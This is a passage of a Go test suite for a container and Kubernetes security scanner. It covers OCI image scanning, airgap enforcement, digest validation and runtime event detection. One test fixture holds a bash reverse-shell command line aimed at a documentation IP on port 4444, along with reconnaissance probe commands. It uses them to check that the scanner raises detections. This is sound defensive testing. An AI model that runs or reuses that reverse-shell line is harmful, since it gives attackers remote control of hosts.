		if !hasWarningContaining(report.Warnings, "not signature-verified") {
			t.Fatalf("unverified warnings = %v", report.Warnings)
		}
	})

	t.Run("offline without bundle", func(t *testing.T) {
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			AirgapMode:           true,
			DisableOutboxWorkers: true,
		})
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if report.Complete || !report.Partial {
			t.Fatalf("no bundle report = %+v", report)
		}
		if !hasWarningContaining(report.Warnings, "no verified advisory bundle") {
			t.Fatalf("no bundle warnings = %v", report.Warnings)
		}
	})
}

func hasWarningContaining(warnings []string, needle string) bool {
	for _, warning := range warnings {
		if strings.Contains(warning, needle) {
			return true
		}
	}
	return false
}

func TestOCIScanAirgapRejectsRemotePull(t *testing.T) {
	t.Parallel()
	mock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		AirgapMode:          true,
		OCIOnlineOSVQuerier: mock,
	})
	body, err := json.Marshal(OCIScanRequest{ImageRef: "ghcr.io/acme/web:1.0"})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), body)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("status = %d, want 422: %s", rr.Code, rr.Body.String())
	}
	if mock.callCount() != 0 {
		t.Fatalf("airgap remote pull invoked OSV %d times", mock.callCount())
	}

	mixedBody, err := json.Marshal(OCIScanRequest{
		ImageRef: "ghcr.io/acme/web:1.0",
		Packages: []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}},
	})
	if err != nil {
		t.Fatalf("marshal mixed request: %v", err)
	}
	rr = postOCIScan(t, s, k8sOCIAdminPrincipal(), mixedBody)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("mixed airgap status = %d, want 422: %s", rr.Code, rr.Body.String())
	}
	if mock.callCount() != 0 {
		t.Fatalf("mixed airgap request invoked OSV %d times", mock.callCount())
	}
}

func TestOCIScanRejectsMixedImageRefAndPackages(t *testing.T) {
	t.Parallel()
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: &k8sOCIMockOSV{},
	})
	body, err := json.Marshal(OCIScanRequest{
		ImageRef: "ghcr.io/acme/web:1.0",
		Packages: []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}},
	})
	if err != nil {
		t.Fatalf("marshal mixed request: %v", err)
	}
	rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), body)
	if rr.Code != http.StatusBadRequest {
		t.Fatalf("mixed online status = %d, want 400: %s", rr.Code, rr.Body.String())
	}
}

func TestOCIScanImageDigestValidation(t *testing.T) {
	t.Parallel()
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:             analyzer.New(nil),
		Triage:               offlineTriage(),
		DisableOSVNetwork:    true,
		DisableOutboxWorkers: true,
	})
	p := k8sOCIAdminPrincipal()
	packages := []oci.ImagePackage{{Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm"}}
	for _, bad := range []string{
		"not-a-digest",
		"sha256:xyz",
		"sha256:" + strings.Repeat("g", 64),
		"sha256:" + strings.Repeat("a", 63),
		"sha256:" + strings.Repeat("a", 65),
	} {
		body, err := json.Marshal(OCIScanRequest{ImageDigest: bad, Packages: packages})
		if err != nil {
			t.Fatalf("marshal request: %v", err)
		}
		rr := postOCIScan(t, s, p, body)
		if rr.Code != http.StatusBadRequest {
			t.Fatalf("digest %q status = %d, want 400: %s", bad, rr.Code, rr.Body.String())
		}
	}
	validDigest := "sha256:" + strings.Repeat("a", 64)
	body, err := json.Marshal(OCIScanRequest{ImageDigest: "  " + strings.ToUpper(validDigest) + " ", Packages: packages})
	if err != nil {
		t.Fatalf("marshal valid request: %v", err)
	}
	rr := postOCIScan(t, s, p, body)
	if rr.Code != http.StatusOK {
		t.Fatalf("valid digest status = %d, want 200: %s", rr.Code, rr.Body.String())
	}
	var report oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
		t.Fatalf("decode report: %v", err)
	}
	if report.Image.Digest != validDigest {
		t.Fatalf("normalized digest = %q, want %q", report.Image.Digest, validDigest)
	}
}

func TestK8sEvaluateMalformedAuditReportsIncomplete(t *testing.T) {
	t.Parallel()
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
	})
	body, err := json.Marshal(K8sEvaluateRequest{AuditLog: "not-json\n{broken}\n"})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	rr := postK8sEvaluate(t, s, k8sOCIViewerPrincipal(), body)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}
	var resp K8sEvaluateResponse
	if err := json.Unmarshal(rr.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode response: %v", err)
	}
	if resp.Complete {
		t.Fatalf("malformed audit log must report incomplete: %+v", resp)
	}
	if resp.Audit == nil || resp.Audit.MalformedLines != 2 {
		t.Fatalf("malformed counters = %+v", resp.Audit)
	}
	if !hasWarningContaining(resp.Warnings, "2 malformed audit log line(s) skipped") {
		t.Fatalf("warnings = %v", resp.Warnings)
	}
	if !hasWarningContaining(resp.Audit.Warnings, "2 malformed audit log line(s) skipped") {
		t.Fatalf("audit warnings = %v", resp.Audit.Warnings)
	}
}

func assertStreamedJSONMatches(t *testing.T, expected any, streamed []byte) {
	t.Helper()
	wantRaw, err := json.Marshal(expected)
	if err != nil {
		t.Fatalf("marshal expected: %v", err)
	}
	var want, got any
	if err := json.Unmarshal(wantRaw, &want); err != nil {
		t.Fatalf("decode expected: %v", err)
	}
	if err := json.Unmarshal(streamed, &got); err != nil {
		t.Fatalf("decode streamed: %v", err)
	}
	if !reflect.DeepEqual(want, got) {
		t.Fatalf("streamed JSON mismatch:\nwant=%s\ngot=%s", wantRaw, streamed)
	}
}

func TestK8sOCIStreamingResponseEncoders(t *testing.T) {
	t.Parallel()
	evaluatedAt := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	k8sResp := &K8sEvaluateResponse{
		ClusterName:   "c1",
		CloudProvider: "eks",
		Complete:      true,
		Posture: &k8s.PostureReport{
			ClusterName: "c1",
			EvaluatedAt: evaluatedAt,
			Complete:    true,
			Summary:     k8s.PostureSummary{TotalFindings: 1, High: 1, PodsScanned: 2},
			Findings: []k8s.PostureFinding{{
				RuleID: "K8S-001", Severity: models.SeverityHigh, Title: "Privileged container",
				Description: "desc", Resource: "web", Kind: "Pod", Remediation: "fix",
			}},
			Warnings: []string{"posture warning"},
		},
		Audit: &k8s.AuditReport{
			LinesScanned:   3,
			MalformedLines: 1,
			Findings: []k8s.AuditFinding{{
				AuditID: "a1", Timestamp: evaluatedAt, RuleID: "K8S-AUDIT-001",
				Severity: models.SeverityHigh, Title: "Interactive pod access",
				Verb: "create", User: "alice", Resource: "pods",
			}},
			Warnings: []string{"audit warning"},
		},
		AttackPaths: []models.AttackPath{{
			ID: "p1", Kind: models.AttackPathK8sRuntimePod, Severity: models.SeverityHigh, Title: "path",
		}},
		Warnings: []string{"top warning"},
	}
	buf, err := encodeK8sEvaluateResponse(k8sResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode k8s response: %v", err)
	}
	assertStreamedJSONMatches(t, k8sResp, buf.buf.Bytes())
	if _, err := encodeK8sEvaluateResponse(k8sResp, 64); !errors.Is(err, errScanResponseTooLarge) {
		t.Fatalf("small k8s limit error = %v", err)
	}

	cleanResp := &K8sEvaluateResponse{Complete: false}
	buf, err = encodeK8sEvaluateResponse(cleanResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode clean k8s response: %v", err)
	}
	assertStreamedJSONMatches(t, cleanResp, buf.buf.Bytes())

	ociResp := &OCIScanResponse{
		Image:     oci.ImageMetadata{Reference: "example.local/app:1.0", Digest: "sha256:" + strings.Repeat("a", 64), OS: "linux", Arch: "amd64"},
		ScannedAt: evaluatedAt,
		Complete:  false,
		Partial:   true,
		Summary:   oci.ScanSummary{TotalPackages: 2, RemovedPackages: 1, TotalVulns: 1, High: 1},
		Packages: []oci.ImagePackage{
			{Name: "openssl", Version: "1.0.1", Ecosystem: "Ubuntu", Manager: "dpkg"},
			{Name: "zlib", Version: "1.2.3", Ecosystem: "Ubuntu", Manager: "dpkg"},
		},
		RemovedPackages: []oci.ImagePackage{{Name: "old", Version: "0.1", Ecosystem: "Ubuntu", Manager: "dpkg"}},
		Vulnerabilities: []oci.ImageVulnerability{{
			VulnID: "CVE-2024-1", CVEIDs: []string{"CVE-2024-1"}, Severity: models.SeverityHigh,
			Package: "openssl", Version: "1.0.1", Ecosystem: "Ubuntu", Manager: "dpkg",
			FindingOrigin: oci.FindingOriginOCIImage,
		}},
		VEXSuppressed:     []oci.VEXSuppression{{VulnID: "CVE-2024-2", Package: "zlib", Version: "1.2.3", Status: "not_affected"}},
		Warnings:          []string{"w1", "w2"},
		FindingOrigin:     oci.FindingOriginOCIImage,
		DigestVerified:    true,
		CorrelationStatus: oci.CorrelationStatusCorrelated,
		CorrelationReason: "verified_manifest_digest_and_platform_match",
		CorrelatedContainers: []oci.ContainerCorrelation{{
			HostID: "h1", Hostname: "edge-1", ContainerID: "c1", ContainerName: "web",
			Image: "example.local/app:1.0", ImageDigest: "sha256:" + strings.Repeat("a", 64),
			Platform: "linux/amd64", PlatformSource: "container_explicit", MatchedDigest: "sha256:" + strings.Repeat("a", 64),
		}},
		CacheHit:            true,
		AdvisoryReevaluated: true,
		Limitations:         []string{"lim1", "lim2"},
	}
	buf, err = encodeOCIScanResponse(ociResp, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode oci response: %v", err)
	}
	assertStreamedJSONMatches(t, ociResp, buf.buf.Bytes())
	if _, err := encodeOCIScanResponse(ociResp, 64); !errors.Is(err, errScanResponseTooLarge) {
		t.Fatalf("small oci limit error = %v", err)
	}
	nilSlices := &oci.ScanReport{Complete: true}
	buf, err = encodeOCIScanResponse(nilSlices, maxK8sOCIResponseBytes)
	if err != nil {
		t.Fatalf("encode nil slice oci response: %v", err)
	}
	assertStreamedJSONMatches(t, nilSlices, buf.buf.Bytes())
	if !strings.Contains(string(buf.buf.Bytes()), `"digest_verified":false`) {
		t.Fatalf("digest_verified false missing from streamed JSON: %s", buf.buf.Bytes())
	}
}

func TestOCIScanDisableOSVNetworkOverridesInjectedQuerier(t *testing.T) {
	t.Parallel()
	packagesReq, err := json.Marshal(OCIScanRequest{Packages: []oci.ImagePackage{{
		Name: "openssl", Version: "1.0.0", Ecosystem: "npm", Manager: "npm",
	}}})
	if err != nil {
		t.Fatalf("marshal request: %v", err)
	}
	vulnResp := map[string][]analyzer.Vulnerability{
		"openssl@1.0.0": {{ID: "CVE-2026-0009", Severity: models.SeverityHigh, Summary: "injected"}},
	}

	t.Run("disable network overrides injection", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			DisableOSVNetwork:    true,
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier != nil {
			t.Fatal("DisableOSVNetwork must force ociOSVQuerier to nil")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if mock.callCount() != 0 {
			t.Fatalf("injected OSV querier called %d times under DisableOSVNetwork", mock.callCount())
		}
		if report.Complete || len(report.Vulnerabilities) != 0 {
			t.Fatalf("report = %+v", report)
		}
	})

	t.Run("airgap overrides injection", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			AirgapMode:           true,
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier != nil {
			t.Fatal("AirgapMode must force ociOSVQuerier to nil")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		if mock.callCount() != 0 {
			t.Fatalf("injected OSV querier called %d times in airgap mode", mock.callCount())
		}
	})

	t.Run("online uses injected querier", func(t *testing.T) {
		mock := &k8sOCIMockOSV{resp: vulnResp}
		s, _ := newScanHandlerServerWithOptions(t, Options{
			Analyzer:             analyzer.New(nil),
			Triage:               offlineTriage(),
			OCIOnlineOSVQuerier:  mock,
			DisableOutboxWorkers: true,
		})
		if s.ociOSVQuerier == nil {
			t.Fatal("online mode must initialize ociOSVQuerier")
		}
		rr := postOCIScan(t, s, k8sOCIAdminPrincipal(), packagesReq)
		if rr.Code != http.StatusOK {
			t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
		}
		var report oci.ScanReport
		if err := json.Unmarshal(rr.Body.Bytes(), &report); err != nil {
			t.Fatalf("decode report: %v", err)
		}
		if mock.callCount() != 1 {
			t.Fatalf("injected OSV querier calls = %d, want 1", mock.callCount())
		}
		if len(report.Vulnerabilities) != 1 || report.Vulnerabilities[0].VulnID != "CVE-2026-0009" || !report.Complete {
			t.Fatalf("report = %+v", report)
		}
	})
}

func TestOCIScanJSONBoundsAndAggregateLimits(t *testing.T) {
	t.Parallel()
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		OCIOnlineOSVQuerier: &k8sOCIMockOSV{},
	})
	p := k8sOCIAdminPrincipal()
	nulls := `{"packages":[` + strings.Repeat("null,", 100000) + `null]}`
	cases := []struct {
		name string
		body []byte
	}{
		{name: "over 100k array elements", body: []byte(nulls)},
		{name: "unknown field", body: []byte(`{"packages":[{"name":"a","version":"1","ecosystem":"npm","manager":"npm"}],"bogus":true}`)},
		{name: "empty request", body: []byte(`{}`)},
	}
	packages := make([]oci.ImagePackage, 10001)
	for i := range packages {
		packages[i] = oci.ImagePackage{Name: "a", Version: "1", Ecosystem: "npm", Manager: "npm"}
	}
	tooManyPackages, err := json.Marshal(OCIScanRequest{Packages: packages})
	if err != nil {
		t.Fatalf("marshal packages body: %v", err)
	}
	cases = append(cases, struct {
		name string
		body []byte
	}{name: "too many packages", body: tooManyPackages})

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			rr := postOCIScan(t, s, p, tc.body)
			if rr.Code != http.StatusBadRequest {
				t.Fatalf("status = %d, want 400: %s", rr.Code, rr.Body.String())
			}
		})
	}
}

func TestRuntimePodFieldSanitizationAndEvidence(t *testing.T) {
	t.Parallel()
	ps, err := logstore.NewParquetStore(t.TempDir())
	if err != nil {
		t.Fatalf("open parquet log store: %v", err)
	}
	t.Cleanup(func() { _ = ps.Close() })
	s, st := newScanHandlerServerWithOptions(t, Options{
		Analyzer: analyzer.New(nil),
		Triage:   offlineTriage(),
		LogStore: ps,
	})
	ctx := context.Background()
	now := time.Now().UTC()
	tokenHash := strings.Repeat("ab", 32)
	host := models.Host{
		ID: "hst_runtime_pod", WorkspaceID: models.DefaultWorkspaceID, Hostname: "node-1",
		Status: models.HostStatusOnline, AgentTokenHash: tokenHash,
		CreatedAt: now, LastHeartbeatAt: now,
	}
	if err := st.UpsertHost(ctx, host); err != nil {
		t.Fatalf("upsert host: %v", err)
	}
	p := &auth.Principal{
		Kind: auth.PrincipalAgent, ID: "agt_runtime", WorkspaceID: models.DefaultWorkspaceID,
		HostID: host.ID, AgentTokenHash: tokenHash,
	}
	podRaw := "pod\x00" + strings.Repeat("x", 300)
	nsRaw := "ns\x1f" + strings.Repeat("y", 80)
	ctrRaw := "ctr\x7f" + strings.Repeat("c", 70)
	digestRaw := "\x01sha256:" + strings.Repeat("a", 130) + "\n"
	expectedPod := "pod" + strings.Repeat("x", ebpf.MaxPodNameBytes-3)
	expectedNS := "ns" + strings.Repeat("y", ebpf.MaxPodNamespaceBytes-2)
	expectedCtr := "ctr" + strings.Repeat("c", ebpf.MaxContainerNameBytes-3)
	expectedDigest := "sha256:" + strings.Repeat("a", ebpf.MaxImageDigestBytes-len("sha256:"))
	events := []models.RuntimeEvent{{
		Kind: models.RuntimeKindExec, Severity: models.SeverityInfo, PID: 4242, PPID: 1, UID: 0,
		Comm: "bash", Args: "-i >& /dev/tcp/203.0.113.50/4444 0>&1", Timestamp: now,
		PodName: podRaw, PodNamespace: nsRaw, ContainerName: ctrRaw, ImageDigest: digestRaw,
	}}
	for _, probe := range []string{"whoami", "id", "uname", "ip", "ss", "netstat"} {
		events = append(events, models.RuntimeEvent{
			Kind: models.RuntimeKindExec, Severity: models.SeverityInfo, PID: 5000, PPID: 1, UID: 1000,
			Comm: probe, Timestamp: now,
			PodName: podRaw, PodNamespace: nsRaw, ContainerName: ctrRaw, ImageDigest: digestRaw,
		})
	}
	body, err := json.Marshal(map[string]any{"events": events})
	if err != nil {
		t.Fatalf("marshal runtime events: %v", err)
	}
	req := httptest.NewRequest(http.MethodPost, "/api/v1/agent/runtime", bytes.NewReader(body))
	req.Header.Set("Content-Type", "application/json")
	rr := httptest.NewRecorder()
	s.handleAgentRuntime(rr, req, p)
	if rr.Code != http.StatusOK {
		t.Fatalf("status = %d: %s", rr.Code, rr.Body.String())
	}

	logs, err := ps.Query(ctx, models.DefaultWorkspaceID, models.LogQuery{Source: "ebpf", Limit: 100})
	if err != nil {
		t.Fatalf("query runtime logs: %v", err)
	}
	if len(logs.Events) < len(events) {
		t.Fatalf("log events = %d, want at least %d", len(logs.Events), len(events))
	}
	for _, ev := range logs.Events {
		if ev.Fields["pod_name"] != expectedPod || ev.Fields["pod_namespace"] != expectedNS ||
			ev.Fields["container_name"] != expectedCtr || ev.Fields["image_digest"] != expectedDigest {
			t.Fatalf("log pod fields not sanitized: %+v", ev.Fields)
		}
	}

	findings, err := st.ListFindings(ctx, models.DefaultWorkspaceID, store.FindingFilter{
		Category: models.CategoryRuntime, Status: models.FindingStatusOpen,
	})
	if err != nil {
		t.Fatalf("list findings: %v", err)
	}
	sawReverse := false
	sawBehavioral := false
	for _, finding := range findings {
		if finding.RuleID == ebpf.RuleReverseShell {
			sawReverse = true
		}
		if finding.RuleID == ebpf.RuleAgenticReconBurst {
			sawBehavioral = true
		}
		if finding.Evidence["pod_name"] != expectedPod || finding.Evidence["pod_namespace"] != expectedNS ||
			finding.Evidence["container_name"] != expectedCtr || finding.Evidence["image_digest"] != expectedDigest {
			t.Fatalf("finding evidence pod fields not sanitized: rule=%s evidence=%+v", finding.RuleID, finding.Evidence)
		}
	}
	if !sawReverse || !sawBehavioral {
		t.Fatalf("expected reverse shell and behavioral findings, got reverse=%t behavioral=%t findings=%+v", sawReverse, sawBehavioral, findings)
	}

	match := ebpf.DetectionMatch{RuleID: "test-rule", Title: "test"}
	emptyEvidence := runtimeEvidence(models.RuntimeEvent{Kind: models.RuntimeKindExec}, match)
	for _, key := range []string{"pod_name", "pod_namespace", "container_name", "image_digest"} {
		if _, ok := emptyEvidence[key]; ok {
			t.Fatalf("empty pod fields should not add evidence key %q: %+v", key, emptyEvidence)
		}
	}
	populated := runtimeEvidence(models.RuntimeEvent{
		Kind: models.RuntimeKindExec, PodName: "p", PodNamespace: "n", ContainerName: "c", ImageDigest: "d",
	}, match)
	if populated["pod_name"] != "p" || populated["pod_namespace"] != "n" || populated["container_name"] != "c" || populated["image_digest"] != "d" {
		t.Fatalf("runtimeEvidence pod fields = %+v", populated)
	}
}

type apiTestOCITarEntry struct {
	name string
	body []byte
}

func apiTestOCIBuildTar(t *testing.T, entries []apiTestOCITarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, entry := range entries {
		hdr := &tar.Header{Name: entry.name, Typeflag: tar.TypeReg, Mode: 0644, Size: int64(len(entry.body))}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("tar header %q: %v", entry.name, err)
		}
		if _, err := tw.Write(entry.body); err != nil {
			t.Fatalf("tar body %q: %v", entry.name, err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("tar close: %v", err)
	}
	return buf.Bytes()
}

func apiTestOCIDigest(data []byte) string {
	sum := sha256.Sum256(data)
	return "sha256:" + hex.EncodeToString(sum[:])
}

type apiTestBuiltImage struct {
	manifest       []byte
	manifestDigest string
	mediaType      string
	config         []byte
	configDigest   string
	layers         [][]byte
	layerDigests   []string
}

func apiTestOCIBuildImage(t *testing.T, layers [][]byte) apiTestBuiltImage {
	t.Helper()
	configBytes, err := json.Marshal(map[string]any{
		"architecture": "amd64",
		"os":           "linux",
		"config":       map[string]any{},
	})
	if err != nil {
		t.Fatalf("marshal image config: %v", err)
	}
	configDigest := apiTestOCIDigest(configBytes)
	var layerDigests []string
	layerDescs := make([]map[string]any, 0, len(layers))
	for _, layer := range layers {
		digest := apiTestOCIDigest(layer)
		layerDigests = append(layerDigests, digest)
		layerDescs = append(layerDescs, map[string]any{
			"mediaType": "application/vnd.oci.image.layer.v1.tar",
			"digest":    digest,
			"size":      len(layer),
		})
	}
	mediaType := "application/vnd.oci.image.manifest.v1+json"
	manifestBytes, err := json.Marshal(map[string]any{
		"schemaVersion": 2,
		"mediaType":     mediaType,
		"config": map[string]any{
			"mediaType": "application/vnd.oci.image.config.v1+json",
			"digest":    configDigest,
			"size":      len(configBytes),
		},
		"layers": layerDescs,
	})
	if err != nil {
		t.Fatalf("marshal manifest: %v", err)
	}
	return apiTestBuiltImage{
		manifest:       manifestBytes,
		manifestDigest: apiTestOCIDigest(manifestBytes),
		mediaType:      mediaType,
		config:         configBytes,
		configDigest:   configDigest,
		layers:         layers,
		layerDigests:   layerDigests,
	}
}

func apiTestOCIWriteLayout(t *testing.T, dir string, image apiTestBuiltImage) {
	t.Helper()
	blobsDir := filepath.Join(dir, "blobs", "sha256")
	if err := os.MkdirAll(blobsDir, 0755); err != nil {
		t.Fatalf("mkdir blobs: %v", err)
	}
	writeBlob := func(digest string, data []byte) {
		if err := os.WriteFile(filepath.Join(blobsDir, strings.TrimPrefix(digest, "sha256:")), data, 0644); err != nil {
			t.Fatalf("write blob: %v", err)
		}
	}
	writeBlob(image.configDigest, image.config)
	for i, digest := range image.layerDigests {
		writeBlob(digest, image.layers[i])
	}
	writeBlob(image.manifestDigest, image.manifest)
	if err := os.WriteFile(filepath.Join(dir, "oci-layout"), []byte(`{"imageLayoutVersion":"1.0.0"}`), 0644); err != nil {
		t.Fatalf("write oci-layout: %v", err)
	}
	indexBytes, err := json.Marshal(map[string]any{
		"schemaVersion": 2,
		"manifests": []map[string]any{{
			"mediaType": image.mediaType,
			"digest":    image.manifestDigest,
			"size":      len(image.manifest),
			"platform":  map[string]any{"architecture": "amd64", "os": "linux"},
			"annotations": map[string]any{
				"org.opencontainers.image.ref.name": "example.local/test:1.0",
			},
		}},
	})
	if err != nil {
		t.Fatalf("marshal index: %v", err)
	}
	if err := os.WriteFile(filepath.Join(dir, "index.json"), indexBytes, 0644); err != nil {
		t.Fatalf("write index: %v", err)
	}
}

func apiTestOCINextLayout(t *testing.T) (string, apiTestBuiltImage) {
	t.Helper()
	layer := apiTestOCIBuildTar(t, []apiTestOCITarEntry{
		{name: "etc/os-release", body: []byte("ID=debian\nVERSION_ID=12\n")},
		{name: "app/package-lock.json", body: []byte(`{"name":"app","lockfileVersion":3,"packages":{"":{"name":"app","version":"1.0.0"},"node_modules/next":{"version":"15.3.3"}}}`)},
	})
	image := apiTestOCIBuildImage(t, [][]byte{layer})
	dir := t.TempDir()
	apiTestOCIWriteLayout(t, dir, image)
	return dir, image
}

type apiTestOCIExtractor struct {
	mu    sync.Mutex
	pulls int
	inv   oci.ExtractedInventory
}

func (e *apiTestOCIExtractor) ExtractImage(ctx context.Context, rawRef, platform string, limits oci.ExtractLimits) (oci.ExtractedInventory, error) {
	e.mu.Lock()
	e.pulls++
	e.mu.Unlock()
	ref, err := oci.ParseReference(rawRef)
	if err != nil {
		return oci.ExtractedInventory{}, err
	}
	inv := e.inv
	if inv.Meta.Digest == "" {
		inv.Meta.Digest = ref.Digest
	}
	inv.Meta.Registry = ref.Registry
	inv.Meta.Repository = ref.Repository
	inv.Meta.Reference = rawRef
	parts := strings.Split(platform, "/")
	if len(parts) >= 2 {
		inv.Meta.OS = parts[0]
		inv.Meta.Arch = parts[1]
		if len(parts) == 3 {
			inv.Meta.Variant = parts[2]
		} else {
			inv.Meta.Variant = ""
		}
	}
	if ref.Digest != "" && ref.Digest != inv.Meta.Digest {
		inv.Meta.IndexDigest = ref.Digest
	} else {
		inv.Meta.IndexDigest = ""
	}
	inv.DigestVerified = true
	return inv, nil
}

func (e *apiTestOCIExtractor) pullCount() int {
	e.mu.Lock()
	defer e.mu.Unlock()
	return e.pulls
}

const (
	apiTestOCIRegistry   = "registry.example.com"
	apiTestOCIRepository = "org/next"
)

func apiTestNewHub(t *testing.T, extractor *apiTestOCIExtractor, airgap bool) *oci.HubScanner {
	t.Helper()
	hub, err := oci.NewHubScanner(oci.HubScannerConfig{
		Enabled:             true,
		AirgapMode:          airgap,
		AllowedRegistries:   []string{apiTestOCIRegistry},
		AllowedRepositories: map[string][]string{models.DefaultWorkspaceID: {apiTestOCIRegistry + "/" + apiTestOCIRepository}},
		PullerFactory: func(string, *oci.AuthStore) (oci.ImageExtractor, error) {
			return extractor, nil
		},
	})
	if err != nil {
		t.Fatalf("NewHubScanner: %v", err)
	}
	return hub
}

func apiTestPreloadNext(t *testing.T, hub *oci.HubScanner, layoutDir string) oci.DigestCacheKey {
	t.Helper()
	key, err := hub.PreloadLocalOCI(context.Background(), models.DefaultWorkspaceID, apiTestOCIRegistry, apiTestOCIRepository, layoutDir, "linux/amd64", oci.DefaultExtractLimits())
	if err != nil {
		t.Fatalf("PreloadLocalOCI: %v", err)
	}
	return key
}

const apiTestOCIBundleV1 = `{"generated_at":"2026-01-01T00:00:00Z","advisories":[]}`

const apiTestOCIBundleV2 = `{
	"generated_at":"2026-01-02T00:00:00Z",
	"advisories":[{
		"id":"CVE-2025-55182",
		"aliases":["GHSA-react2shell"],
		"summary":"React2Shell",
		"severity":"critical",
		"affected_packages":[{"name":"next","ecosystem":"npm","introduced":"0","fixed":"15.3.4"}],
		"fixed_versions":["15.3.4"]
	}]
}`

func TestOCIScanAirgapHubOverrideZeroPullZeroOSV(t *testing.T) {
	t.Parallel()
	layoutDir, image := apiTestOCINextLayout(t)
	extractor := &apiTestOCIExtractor{}
	hub := apiTestNewHub(t, extractor, false)
	key := apiTestPreloadNext(t, hub, layoutDir)
	osvMock := &k8sOCIMockOSV{}
	s, _ := newScanHandlerServerWithOptions(t, Options{
		Analyzer:            analyzer.New(nil),
		Triage:              offlineTriage(),
		AirgapMode:          true,
		OCIHubScanner:       hub,
		OCIOnlineOSVQuerier: osvMock,
	})
	if s.ociHubScanner != hub || !hub.AirgapMode() {
		t.Fatalf("server did not enforce hub airgap mode: scanner=%v airgap=%v", s.ociHubScanner != nil, hub.AirgapMode())
	}
	p := k8sOCIAdminPrincipal()

	missBody, err := json.Marshal(OCIScanRequest{
		Registry:       apiTestOCIRegistry,
		Repository:     apiTestOCIRepository,
		ImageDigest:    "sha256:" + strings.Repeat("f", 64),
		Platform:       "linux/amd64",
		UseDigestCache: true,
	})
	if err != nil {
		t.Fatalf("marshal miss request: %v", err)
	}
	rr := postOCIScan(t, s, p, missBody)
	if rr.Code != http.StatusUnprocessableEntity {
		t.Fatalf("airgap cache miss status = %d, want 422: %s", rr.Code, rr.Body.String())
	}

	hitBody, err := json.Marshal(OCIScanRequest{
		Registry:       apiTestOCIRegistry,
		Repository:     apiTestOCIRepository,
		ImageDigest:    key.ManifestDigest,
		Platform:       key.Platform,
		UseDigestCache: true,
	})
	if err != nil {
		t.Fatalf("marshal hit request: %v", err)
	}
	rr = postOCIScan(t, s, p, hitBody)
	if rr.Code != http.StatusOK {
		t.Fatalf("airgap cache hit status = %d: %s", rr.Code, rr.Body.String())
	}
	if !strings.Contains(rr.Body.String(), `"digest_verified":true`) {
		t.Fatalf("hit response missing digest_verified true: %s", rr.Body.String())
	}
	var hit oci.ScanReport
	if err := json.Unmarshal(rr.Body.Bytes(), &hit); err != nil {
		t.Fatalf("decode hit report: %v", err)
	}
	if !hit.CacheHit || !hit.AdvisoryReevaluated || !hit.DigestVerified || hit.FindingOrigin != oci.FindingOriginOCIImage {
		t.Fatalf("hit flags = %+v", hit)
	}
	if hit.Image.Digest != image.manifestDigest {
		t.Fatalf("hit digest = %q, want %q", hit.Image.Digest, image.manifestDigest)
	}

	reevalRef := apiTestOCIRegistry + "/" + apiTestOCIRepository + "@" + key.ManifestDigest
	reevalHitBody, err := json.Marshal(OCIScanRequest{ImageRef: reevalRef, Platform: "linux/amd64", ReevaluateCached: true})
	if err != nil {
		t.Fatalf("marshal reeval hit: %v", err)
	}
	rr = postOCIScan(t, s, p, reevalHitBody)
	if rr.Code != http.StatusOK {
